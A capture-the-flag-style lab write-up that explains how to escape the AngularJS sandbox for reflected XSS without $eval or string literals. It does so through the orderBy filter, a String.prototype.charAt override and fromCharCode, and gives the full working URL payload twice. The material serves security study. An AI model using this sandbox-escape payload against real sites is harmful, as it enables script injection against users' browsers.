## Lab Information

- **Type:** Reflected XSS / Client-side template injection
    
- **Framework:** AngularJS
    
- **Context:** AngularJS expression
    
- **Functionality:** Search
    
- **Restrictions:**
    
    - `$eval` is unavailable
        
    - String literals cannot be used
        
- **Goal:** Escape the AngularJS sandbox and execute `alert()`.
    

---

# 1. Lab Description

The application uses AngularJS in an unusual way.

The important restrictions are:

```text
$eval        → unavailable
String       → cannot be used
```

The goal is to escape the AngularJS sandbox and execute:

```javascript
alert(1)
```

without using `$eval` or string literals.

---

# 2. Identify AngularJS

I inspected the resources and found:

```text
/resources/js/angular.js
```

This confirmed that the application uses AngularJS.

However, simply knowing that AngularJS is present is not enough. I needed to identify whether my input was actually being processed as an AngularJS expression.

---

# 3. Initial AngularJS Expression Test

I tried:

```text
{{1+1}}
```

The page returned it literally:

```text
{{1+1}}
```

So the search input was not directly interpreted as an AngularJS expression in that location.

This was an important observation because it prevented me from blindly using normal AngularJS payloads.

---

# 4. Test String Handling

I tried:

```text
'alert(1)'
```

The application returned:

```html
&apos;alert(1)&apos;
```

This showed that quote characters were being HTML-encoded.

Therefore, a normal payload such as:

```javascript
{{constructor.constructor('alert(1)')()}}
```

was not suitable for this lab because it relies on a string literal.

The lab explicitly states:

```text
No strings
```

---

# 5. Finding the AngularJS Sink

I inspected the AngularJS source and found the `orderBy` filter:

```javascript
a("orderBy", Bd);

Bd.$inject = ["$parse"];
```

Inside the filter:

```javascript
if ("" !== a && (h = b(a), h.constant))
```

The important part is that:

```text
b
```

is `$parse`.

Therefore, `orderBy` can cause AngularJS to parse an attacker-controlled expression.

Conceptually:

```text
orderBy
   ↓
$parse()
   ↓
AngularJS expression evaluation
```

This provides an alternative to `$eval`, which the lab says is unavailable.

---

# 6. Why `orderBy` Is Important

The vulnerable functionality can be thought of as:

```text
[1] | orderBy:EXPRESSION
```

The `EXPRESSION` is passed to AngularJS's `$parse()`.

Therefore, `orderBy` can be abused as an expression evaluation sink.

This is why the final payload contains:

```text
|orderBy:
```

---

# 7. The Main Problem: No Strings

Normally, we could try something like:

```javascript
constructor.constructor('alert(1)')()
```

But the lab prevents the use of strings.

So we need to construct the required JavaScript code without writing:

```text
"alert(1)"
```

or:

```text
'alert(1)'
```

---

# 8. Obtaining the String Constructor

JavaScript objects have a `toString()` method.

We can access its constructor:

```javascript
toString().constructor
```

Conceptually:

```text
toString()
    ↓
String function
    ↓
String constructor
```

This gives access to useful String functionality without writing a string literal.

---

# 9. Breaking the AngularJS Sandbox

The payload uses:

```javascript
toString().constructor.prototype.charAt=[].join
```

This replaces:

```javascript
String.prototype.charAt
```

with:

```javascript
Array.prototype.join
```

The purpose is to interfere with AngularJS's sandbox checks.

Conceptually:

```text
String.prototype.charAt
        ↓
replaced with
        ↓
Array.prototype.join
        ↓
AngularJS sandbox protection is bypassed
```

This is the key sandbox-escape step.

---

# 10. Creating JavaScript Without Strings

We need to create:

```javascript
x=alert(1)
```

without using a string.

We can use:

```javascript
String.fromCharCode(...)
```

through:

```javascript
toString().constructor.fromCharCode(...)
```

The character codes are:

```text
x  = 120
=  = 61
a  = 97
l  = 108
e  = 101
r  = 114
t  = 116
(  = 40
1  = 49
)  = 41
```

Therefore:

```javascript
toString().constructor.fromCharCode(
    120,61,97,108,101,114,116,40,49,41
)
```

produces:

```javascript
x=alert(1)
```

No string literal is used.

---

# 11. Final Payload

The successful payload was:

```text
?search=1&toString().constructor.prototype.charAt%3d[].join;[1]|orderBy:toString().constructor.fromCharCode(120,61,97,108,101,114,116,40,49,41)=1
```

Decoded conceptually:

```text
search=1
&
toString().constructor.prototype.charAt=[].join
;
[1]|orderBy:
toString().constructor.fromCharCode(
    120,61,97,108,101,114,116,40,49,41
)
=1
```

---

# 12. Payload Breakdown

### Step 1

```javascript
toString().constructor
```

Accesses the String constructor.

### Step 2

```javascript
toString().constructor.prototype.charAt=[].join
```

Overrides `String.prototype.charAt` with `Array.prototype.join` to bypass the AngularJS sandbox protection.

### Step 3

```text
[1]|orderBy:
```

Uses the `orderBy` filter as an expression-evaluation path through `$parse`.

### Step 4

```javascript
toString().constructor.fromCharCode(...)
```

Constructs the JavaScript expression without using string literals.

### Step 5

The character codes produce:

```javascript
x=alert(1)
```

which results in:

```javascript
alert(1)
```

---

# 13. Attack Flow

```text
Search parameter
       ↓
Reflected into AngularJS-controlled context
       ↓
orderBy filter
       ↓
$parse()
       ↓
AngularJS expression evaluation
       ↓
toString().constructor
       ↓
String constructor
       ↓
Overwrite charAt()
       ↓
Escape AngularJS sandbox
       ↓
String.fromCharCode()
       ↓
Create x=alert(1)
       ↓
alert(1)
```

---

# 14. Important Lessons

## `$eval` is not the only AngularJS evaluation mechanism

Even if:

```text
$eval → unavailable
```

other AngularJS functionality may internally use:

```text
$parse()
```

For this lab, `orderBy` provides the useful path.

---

## Test framework functionality, not just the page

Finding:

```text
angular.js
```

is only the beginning.

Look inside the framework for interesting functionality such as:

```text
$parse
$compile
$interpolate
orderBy
```

---

## Sandbox restrictions can sometimes be bypassed through prototypes

The important technique here was manipulating:

```javascript
String.prototype.charAt
```

rather than directly calling a forbidden function.

---

## No strings doesn't mean no strings can be created

Instead of:

```javascript
'alert(1)'
```

we constructed the characters using:

```javascript
String.fromCharCode(...)
```

This is a useful concept when a challenge blocks quotes or string literals.

---

# Final Solution

```text
?search=1&toString().constructor.prototype.charAt%3d[].join;[1]|orderBy:toString().constructor.fromCharCode(120,61,97,108,101,114,116,40,49,41)=1
```

### Core idea

```text
orderBy
   ↓
$parse()
   ↓
prototype manipulation
   ↓
sandbox escape
   ↓
fromCharCode()
   ↓
x=alert(1)
   ↓
XSS
```

**Key takeaway:** In AngularJS sandbox challenges, don't focus only on `$eval`. Look for other framework features that invoke `$parse()`, then investigate prototype manipulation and ways to construct JavaScript without string literals.